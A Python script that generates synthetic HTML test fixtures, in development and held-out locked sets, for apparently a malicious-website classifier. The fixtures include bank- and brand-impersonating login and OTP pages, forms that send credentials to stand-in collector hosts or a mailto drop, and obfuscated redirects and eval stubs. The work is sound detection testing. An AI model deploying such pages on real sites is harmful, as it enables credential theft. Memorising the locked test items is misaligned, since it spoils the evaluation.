"""Author W22 development and held-out controlled replay fixtures (fresh, not W21 locked)."""
from __future__ import annotations
import hashlib, json
from pathlib import Path
ROOT = Path(__file__).resolve().parents[2]
BASE = ROOT / "corpus" / "w22"
BENIGN_CATS = {"benign", "unknown", "unwanted_promotional"}

def page(title: str, body: str, head: str = "") -> str:
    return f"<!doctype html><html><head><title>{title}</title>{head}</head><body>{body}</body></html>"

def fixture(fid: str, url: str, html: str, cats: list[str], hard: bool = False, dynamic: bool = False, simulate: str = "") -> dict:
    return {"item_id": fid, "url": url, "html": html, "expected_categories": cats,
            "label": "benign" if set(cats) <= BENIGN_CATS else "malicious",
            "hard_negative": hard, "dynamic_subset": dynamic, "simulate": simulate}
def dev_fixtures() -> list[dict]:
    out = []
    out.append(fixture("w22dev_fin_bank", "https://meezan-secure-session.example/account",
        page("Meezan Bank Digital Banking - Login", '<form action="/verify"><input type="password" name="password"></form><p>Sign in to your bank account with your password to continue.</p>'),
        ["financial_phishing", "credential_harvesting", "brand_impersonation"]))
    out.append(fixture("w22dev_fin_otp", "https://hbl-wallet-verify.example/otp",
        page("HBL Wallet Verification", '<form action="/verify"><input name="otp"></form><p>Enter the OTP sent to your phone to verify your wallet account.</p>'),
        ["financial_phishing", "otp_harvesting", "brand_impersonation"]))
    out.append(fixture("w22dev_cred_brandless", "https://secure-48192.example/iniciar",
        page("Iniciar sesión - Portal", '<form action="/login"><input type="email" name="email"><input type="password" name="password"></form><p>Correo electrónico y contraseña. Iniciar sesión.</p>'),
        ["credential_harvesting"]))
    out.append(fixture("w22dev_cred_org_mismatch", "https://autoconfig.vendor-net.example/",
        page("Acme Hosting Account Control Center", '<form action="/login"><input name="username"><input type="password" name="password"></form><p>Login Username Password</p>'),
        ["credential_harvesting"]))
    out.append(fixture("w22dev_cred_external_base", "https://secure-billing.example/account",
        page("Account Secure", '<form action="submit"><input type="password" name="password"></form><p>Enter your password to verify your account.</p>', '<base href="https://collector.example/gate/">'),
        ["credential_harvesting"]))
    out.append(fixture("w22dev_otp_generic", "https://phone-confirm-881.example/code",
        page("Phone Confirmation", '<form action="/code"><input name="otp"></form><p>Enter the OTP sent to your phone.</p>'),
        ["otp_harvesting"]))
    out.append(fixture("w22dev_brand", "https://amazon-account-review.example/signin",
        page("Amazon Account Login", "<p>Sign in to review your account.</p>"),
        ["brand_impersonation"]))
    out.append(fixture("w22dev_dynamic_brandless", "https://app-73910.example/inicio",
        page("Loading", '<div id="app"></div><script>document.title="Iniciar sesión - Portal";document.getElementById("app").innerHTML=\'<form action="/login"><input type="email" name="email"><input type="password" name="password"></form><p>Correo electrónico y contraseña. Iniciar sesión.</p>\';</script>'),
        ["credential_harvesting"], dynamic=True))
    out.append(fixture("w22dev_payment", "https://fast-profit-plan.example/start",
        page("Guaranteed Investment Profit", '<p>Double your investment with guaranteed profit. Pay the release fee with gift card. Send payment to crypto wallet address 0x52908400098527886e0f7030069857d2e4169ee7.</p><a href="https://pay-collect-portal.example/checkout">Pay now to claim</a>'),
        ["payment_investment_scam"]))
    out.append(fixture("w22dev_malware", "https://free-driver-update.example/install",
        page("Driver Update Setup", '<p>Download install setup.exe update now.</p><a href="/downloads/setup-driver.exe">Download setup.exe</a><script>eval(String.fromCharCode(' + ','.join(['65']*25) + '))</script>'),
        ["malware_distribution"]))
    out.append(fixture("w22dev_redirect_meta", "https://link-forward.example/out",
        page("Redirecting", '<p>Please wait.</p>', '<meta http-equiv="refresh" content="0;url=https://claim-center.example/reward">'),
        ["malicious_redirect"]))
    out.append(fixture("w22dev_redirect_obf_js", "https://plain-shell.example/out",
        page("Loading", '<p>Please wait.</p><script>document.location=atob("aHR0cHM6Ly9jbGFpbS1jZW50ZXIuZXhhbXBsZS9yZXdhcmQ=");</script>'),
        ["malicious_redirect"]))
    out.append(fixture("w22dev_redirect_double_encoded", "https://relay-out.example/go",
        page("Continue", '<a href="https://relay-out.example/go?url=https%253A%252F%252Fclaim-center.example%252Freward">Continue</a>'),
        ["malicious_redirect"]))
    out.append(fixture("w22dev_compromised", "https://community-bakery.example/news",
        page("Community Bakery News", '<p>Fresh bread this weekend.</p><script>eval(String.fromCharCode(' + ','.join(['66']*25) + '))</script>'),
        ["compromised_website"]))
    out.append(fixture("w22dev_spam", "https://free-robux-zone.example/free",
        page("Free Robux Generator", "<p>Free robux generator no verification casino free spins bonus.</p>"),
        ["spam_seo"]))
    out.append(fixture("w22dev_promo", "https://clearance-coupon.example/sale",
        page("Winter Clearance", "<p>Buy now 70% off limited offer coupon cashback free shipping best price cheap deals.</p>"),
        ["unwanted_promotional"]))
    out.append(fixture("w22dev_benign", "https://river-garden.example/about",
        page("River Garden About", "<p>A community garden growing vegetables and flowers.</p>"),
        ["benign"], hard=True))
    out.append(fixture("w22dev_unknown", "https://unknown-status.example/x",
        page("", ""), ["unknown"], hard=True, simulate="unavailable"))
    out.append(fixture("w22dev_hn_official_login", "https://www.hbl.com/ebanking",
        page("HBL Internet Banking - Login", '<form method="post" action="/ebanking/login"><input type="password" name="password"></form><p>Sign in with your password.</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22dev_hn_ordinary_login", "https://portal.northwind-logistics.com/login",
        page("Northwind Logistics Portal", '<form action="/session"><input type="email" name="email"><input type="password" name="password"></form><p>Email Password Sign in</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22dev_hn_hidden_fields", "https://harbor-events.example/book",
        page("Harbor Events", '<form action="/book"><input type="hidden" name="code" value="x"><input type="hidden" name="pin" value="y"><input type="email" name="email"></form><p>Reserve a table.</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22dev_hn_self_refresh", "https://weather-live.example/radar",
        page("Weather Radar", '<p>Live radar updates.</p>', '<meta http-equiv="refresh" content="600">'),
        ["benign"], hard=True))
    out.append(fixture("w22dev_hn_analytics", "https://daily-howto.example/guide",
        page("Daily How To", '<p>Step by step guide.</p><script src="https://ads.pubmatic.com/AdServer/js/pwt.js"></script><script>var googletag=googletag||{};googletag.cmd=googletag.cmd||[];window.location="https://cdn.adsninja.ca/loader.js";</script>'),
        ["benign"], hard=True))
    out.append(fixture("w22dev_hn_checkout", "https://book-store.example/pay",
        page("Book Store Checkout", '<form action="https://checkout.stripe.com/pay"><input type="text" name="card_number"><input type="password" name="cvv"></form><p>Pay with card or PayPal.</p><a href="https://www.paypal.com/checkoutnow">PayPal</a>'),
        ["benign"], hard=True))
    out.append(fixture("w22dev_hn_article", "https://money-basics.example/learn",
        page("Money Basics", "<p>Investment returns depend on risk; long-term profit is not guaranteed. Learn how savings work.</p>"),
        ["benign"], hard=True))
    out.append(fixture("w22dev_dynamic_benign", "https://app-render-garden.example/post",
        page("Loading", '<div id="app"></div><script>document.getElementById("app").innerHTML="<h1>Weekend Garden Notes</h1><p>Planting tomatoes and herbs this weekend.</p>";</script>'),
        ["benign"], hard=True, dynamic=True))
    return out

def write_set(rel: str, fixtures: list[dict]) -> None:
    out_dir = BASE / rel; html_dir = out_dir / "html"; html_dir.mkdir(parents=True, exist_ok=True)
    rows = []
    for f in fixtures:
        raw = f["html"].encode("utf-8"); sha = hashlib.sha256(raw).hexdigest()
        name = f["item_id"] + ".html"; (html_dir / name).write_bytes(raw)
        row = {k: v for k, v in f.items() if k != "html"}
        row.update({"track": "websites", "split": "dev" if rel == "dev" else "curated_locked",
                    "source_id": "w22_curated_fixtures", "source_label": f["label"],
                    "html_path": f"corpus/w22/{rel}/html/{name}", "html_sha256": sha,
                    "provenance": f"w22_curated_fixtures::{f['item_id']}::sha256={sha}",
                    "license": "synthetic project fixture; Apache-2.0"})
        rows.append(row)
    (out_dir / "curated.jsonl").write_text("".join(json.dumps(r, ensure_ascii=False) + "\n" for r in rows), encoding="utf-8")
    print(rel, len(rows))
def locked_fixtures() -> list[dict]:
    out = []
    out.append(fixture("w22lock_fin_bank", "https://ubl-secure-portal.example/session",
        page("UBL Digital Banking - Login", '<form action="/session"><input type="password" name="password"></form><p>Sign in to your bank account with your password to continue.</p>'),
        ["financial_phishing", "credential_harvesting", "brand_impersonation"]))
    out.append(fixture("w22lock_fin_otp", "https://jazzcash-wallet-check.example/otp",
        page("JazzCash Wallet Verification", '<form action="/verify"><input name="otp"></form><p>Enter the OTP sent to your phone to verify your wallet account.</p>'),
        ["financial_phishing", "otp_harvesting", "brand_impersonation"]))
    out.append(fixture("w22lock_cred_brandless", "https://member-73910.example/iniciar",
        page("Iniciar sesión", '<form action="/login"><input type="email" name="email"><input type="password" name="password"></form><p>Correo electrónico y contraseña. Siguiente.</p>'),
        ["credential_harvesting"]))
    out.append(fixture("w22lock_cred_org_mismatch", "https://sso.bay-vendor.example/",
        page("Bayside Logistics Account Control Center", '<form action="/login"><input name="username"><input type="password" name="password"></form><p>Username Password Login</p>'),
        ["credential_harvesting"]))
    out.append(fixture("w22lock_cred_mailto_action", "https://secure-account.example/verify",
        page("Verify your account", '<form action="mailto:collect@drop.example" method="post"><input type="email" name="email"><input type="password" name="password"></form><p>Enter your password to verify.</p>'),
        ["credential_harvesting"]))
    out.append(fixture("w22lock_cred_base_href", "https://secure-billing.example/account",
        page("Secure Account", '<form action="submit"><input type="password" name="password"></form><p>Enter your password to verify your account.</p>', '<base href="https://collector-gate.example/form/">'),
        ["credential_harvesting"]))
    out.append(fixture("w22lock_otp_generic", "https://confirm-phone-994.example/code",
        page("Phone Confirmation", '<form action="/code"><input name="otp"></form><p>Enter the OTP sent to your phone.</p>'),
        ["otp_harvesting"]))
    out.append(fixture("w22lock_brand", "https://apple-account-review.example/signin",
        page("Apple Account Login", "<p>Sign in to review your account.</p>"),
        ["brand_impersonation"]))
    out.append(fixture("w22lock_payment", "https://crypto-gain-fund.example/start",
        page("Crypto Gain Fund", '<p>Double your investment with guaranteed profit. Pay the release fee with gift card. Send payment to wallet address 0x52908400098527886e0f7030069857d2e4169ee7.</p><a href="https://pay-invoice-portal.example/checkout">Pay now to claim</a>'),
        ["payment_investment_scam"]))
    out.append(fixture("w22lock_malware", "https://driver-update-free.example/install",
        page("Driver Update Setup", '<p>Download install setup.exe update now.</p><a href="/files/driver-setup.exe">Download driver-setup.exe</a><script>eval(String.fromCharCode(' + ','.join(['67']*25) + '))</script>'),
        ["malware_distribution"]))
    out.append(fixture("w22lock_redirect_meta", "https://link-forward.example/out",
        page("Redirecting", '<p>Please wait.</p>', '<meta http-equiv="refresh" content="0;url=https://claim-center.example/reward">'),
        ["malicious_redirect"]))
    out.append(fixture("w22lock_redirect_obf_js", "https://plain-shell.example/go",
        page("Loading", '<p>Please wait.</p><script>document.location=atob("aHR0cHM6Ly9jbGFpbS1jZW50ZXIuZXhhbXBsZS9yZXdhcmQ=");</script>'),
        ["malicious_redirect"]))
    out.append(fixture("w22lock_redirect_double_encoded", "https://relay-out.example/go",
        page("Continue", '<a href="https://relay-out.example/go?url=https%253A%252F%252Fclaim-center.example%252Freward">Continue</a>'),
        ["malicious_redirect"]))
    out.append(fixture("w22lock_compromised", "https://community-library.example/events",
        page("Community Library Events", '<p>Saturday reading group at 10am.</p><script>eval(String.fromCharCode(' + ','.join(['68']*25) + '))</script>'),
        ["compromised_website"]))
    out.append(fixture("w22lock_spam", "https://vip-slots-bonus.example/spin",
        page("Casino Free Spins", "<p>Free spins casino slot bonus and free robux generator.</p>"),
        ["spam_seo"]))
    out.append(fixture("w22lock_promo", "https://shop-sale-zone.example/coupon",
        page("Clearance Coupon", "<p>Buy now 80% off limited offer coupon cashback promo code cheap.</p>"),
        ["unwanted_promotional"]))
    out.append(fixture("w22lock_benign", "https://river-garden.example/about",
        page("River Garden About", "<p>A community garden growing vegetables and flowers.</p>"),
        ["benign"], hard=True))
    out.append(fixture("w22lock_unknown", "https://unknown-status.example/x",
        page("", ""), ["unknown"], hard=True, simulate="unavailable"))
    out.append(fixture("w22lock_hn_official_login", "https://www.hbl.com/ebanking",
        page("HBL Internet Banking - Login", '<form method="post" action="/ebanking/login"><input type="password" name="password"></form><p>Sign in with your password.</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_ordinary_login", "https://portal.contoso-logistics.com/login",
        page("Contoso Logistics Portal", '<form action="/session"><input type="email" name="email"><input type="password" name="password"></form><p>Email Password Sign in</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_hidden_fields", "https://harbor-events.example/book",
        page("Harbor Events", '<form action="/book"><input type="hidden" name="code" value="x"><input type="hidden" name="pin" value="y"><input type="email" name="email"></form><p>Reserve a table.</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_refresh", "https://weather-live.example/radar",
        page("Weather Radar", '<p>Live radar updates.</p>', '<meta http-equiv="refresh" content="600">'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_ads_js", "https://daily-howto.example/guide",
        page("Daily How To", '<p>Step by step guide.</p><script src="https://ads.pubmatic.com/AdServer/js/pwt.js"></script><script>var googletag=googletag||{};googletag.cmd=googletag.cmd||[];window.location="https://cdn.adsninja.ca/loader.js";</script>'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_newsletter", "https://gallery-events.example/subscribe",
        page("Gallery Events", '<form action="https://forms.newsletter-provider.example/join"><input type="email" name="email"></form><p>Subscribe for event updates.</p>'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_checkout", "https://book-store.example/pay",
        page("Book Store Checkout", '<form action="https://checkout.stripe.com/pay"><input type="text" name="card_number"><input type="password" name="cvv"></form><p>Pay with card or PayPal.</p><a href="https://www.paypal.com/checkoutnow">PayPal</a>'),
        ["benign"], hard=True))
    out.append(fixture("w22lock_hn_article", "https://money-basics.example/learn",
        page("Money Basics", "<p>Investment returns depend on risk; long-term profit is not guaranteed. Learn how savings work.</p>"),
        ["benign"], hard=True))
    out.append(fixture("w22lock_dynamic_brandless", "https://app-81234.example/inicio",
        page("Loading", '<div id="app"></div><script>document.title="Iniciar sesión - Portal";document.getElementById("app").innerHTML=\'<form action="/login"><input type="email" name="email"><input type="password" name="password"></form><p>Correo electrónico y contraseña. Iniciar sesión.</p>\';</script>'),
        ["credential_harvesting"], dynamic=True))
    out.append(fixture("w22lock_dynamic_fin", "https://app-render-bank.example/login",
        page("Loading", '<div id="app"></div><script>document.title="HBL Internet Banking - Login";document.getElementById("app").innerHTML=\'<form action="/login"><input type="password" name="password"></form><p>Sign in to your bank account with your password.</p>\';</script>'),
        ["financial_phishing", "credential_harvesting", "brand_impersonation"], dynamic=True))
    out.append(fixture("w22lock_dynamic_payment", "https://app-render-rewards.example/claim",
        page("Loading", '<div id="app"></div><script>document.getElementById("app").innerHTML=\'<h1>Reward Claim</h1><p>Double your investment with guaranteed profit. Pay the release fee with gift card.</p><a href="https://pay-portal-claim.example/gift">Pay now to claim</a>\';</script>'),
        ["payment_investment_scam"], dynamic=True))
    out.append(fixture("w22lock_dynamic_benign", "https://app-render-garden.example/post",
        page("Loading", '<div id="app"></div><script>document.getElementById("app").innerHTML="<h1>Weekend Garden Notes</h1><p>Planting tomatoes and herbs this weekend.</p>";</script>'),
        ["benign"], hard=True, dynamic=True))
    return out

if __name__ == "__main__":
    write_set("dev", dev_fixtures())
    write_set("locked", locked_fixtures())
